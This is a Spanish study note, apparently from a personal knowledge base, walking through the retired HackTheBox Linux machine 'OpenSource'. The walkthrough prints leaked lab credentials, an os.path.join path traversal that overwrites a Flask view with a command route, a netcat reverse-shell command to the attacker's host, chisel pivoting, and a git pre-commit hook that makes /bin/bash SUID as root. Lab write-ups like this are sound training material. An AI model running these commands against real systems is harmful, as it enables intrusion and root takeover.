---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/OpenSource"
formato: máquina
leido: 
aliases:
  - HTB OpenSource
  - OpenSource
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-opensource

## De qué va

Máquina **OpenSource** de HackTheBox (Linux, Media, retirada). Cadena **web → root**: el código fuente descargable tiene un **`.git`** con creds en una rama vieja, un **path traversal** de `os.path.join` da RCE dentro de un contenedor, Gitea tiene la clave SSH, y el privesc es un **git hook** disparado por un cron de root.

## Cadena en una línea

upcloud (Flask/Werkzeug) → descarga de código con **`.git`** → `git log` rama `dev` filtra `dev01:Soulless_Developer#2022` en `settings.json` → **path traversal** por `os.path.join` (sobrescribo `views.py` con ruta absoluta) → RCE → shell en **contenedor** → escaneo interno a `172.17.0.1` → **Gitea** (3000) vía `chisel` → repo con clave SSH → `ssh dev01` → `pspy` ve cron root `git-sync` sobre `/home/dev01` → **git hook `pre-commit`** como root → `chmod u+s /bin/bash`.

## Foothold — .git, path traversal y RCE

> **Técnica:** [[Repositorio .git expuesto]] · [[Path traversal - matriz de referencia]] · [[Análisis de código fuente]]
>
> 1. El código trae `.git` con ramas `dev` y `public`. `git diff` entre commits de `dev` filtra `settings.json` con `http.proxy=http://dev01:Soulless_Developer#2022@...`.
> 2. **Path traversal** en `views.py`: `os.path.join(os.getcwd(),"public","uploads",file_name)` — si `file_name` es **ruta absoluta**, `os.path.join` descarta lo anterior. Subo con ruta `/app/views.py` y lo sobrescribo agregando `@app.route('/cmd/<cmd>')` con `os.popen`.
> 3. **Confirma:** `/cmd/nc 10.10.14.x 443 -e /bin/sh` → shell. `$HOSTNAME` + `ip a` (172.17.0.3) = **contenedor**.

^foothold

## Lateral — pivot a Gitea y clave SSH

> **Técnica:** [[chisel - túnel reverso]] · [[Escaneo interno desde contenedor]] · [[Gitea]]
>
> 1. El gateway `172.17.0.1` tiene puertos extra; **3000** = Gitea. Lo expongo con `chisel client ... R:127.0.0.1:3000`.
> 2. Login en Gitea con `dev01:Soulless_Developer#2022` → repo con clave SSH privada en `.ssh`.
> 3. **Confirma:** `ssh -i id_rsa dev01@...`; `user.txt`.

^lateral

## Root — git hook por cron de root

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (cron) · [[Git hooks - ejecución de código]] · [[Abuso de cron]]
>
> 1. `pspy` muestra `UID=0 ... /usr/local/bin/git-sync`: cron root que hace `git add/commit/push` en `/home/dev01` (mío).
> 2. El hook `.git/hooks/pre-commit` se ejecuta **con el usuario del commit** = root:
>    ```bash
>    echo -e '#!/bin/bash\nchmod u+s /bin/bash' > /home/dev01/.git/hooks/pre-commit
>    chmod +x /home/dev01/.git/hooks/pre-commit
>    touch /home/dev01/trigger   # para que el cron detecte cambios
>    ```
> 3. **Confirma:** espero el cron → `bash -p` → `root`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Repositorio .git expuesto]] · [[Path traversal - matriz de referencia]] · [[chisel - túnel reverso]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-opensource`)
- [ ] Candidato a zettel: **`os.path.join` con ruta absoluta** — path traversal/sobrescritura en Python (el join descarta prefijos). Candidato a fila de matriz de path traversal.
- [ ] Candidato a zettel: **git hooks como vector de RCE** cuando un cron/CI de root hace commit en un repo que controlás. Enlace naranja arriba.

## Notas

Dos joyas transferibles: el leak por **`.git` en descarga** (siempre revisar ramas y diffs, no solo HEAD) y el **comportamiento de `os.path.join`** con argumentos absolutos — una trampa real de Python, no solo de este box. El root es el patrón "proceso privilegiado opera en directorio que controlo": acá vía hook de git.
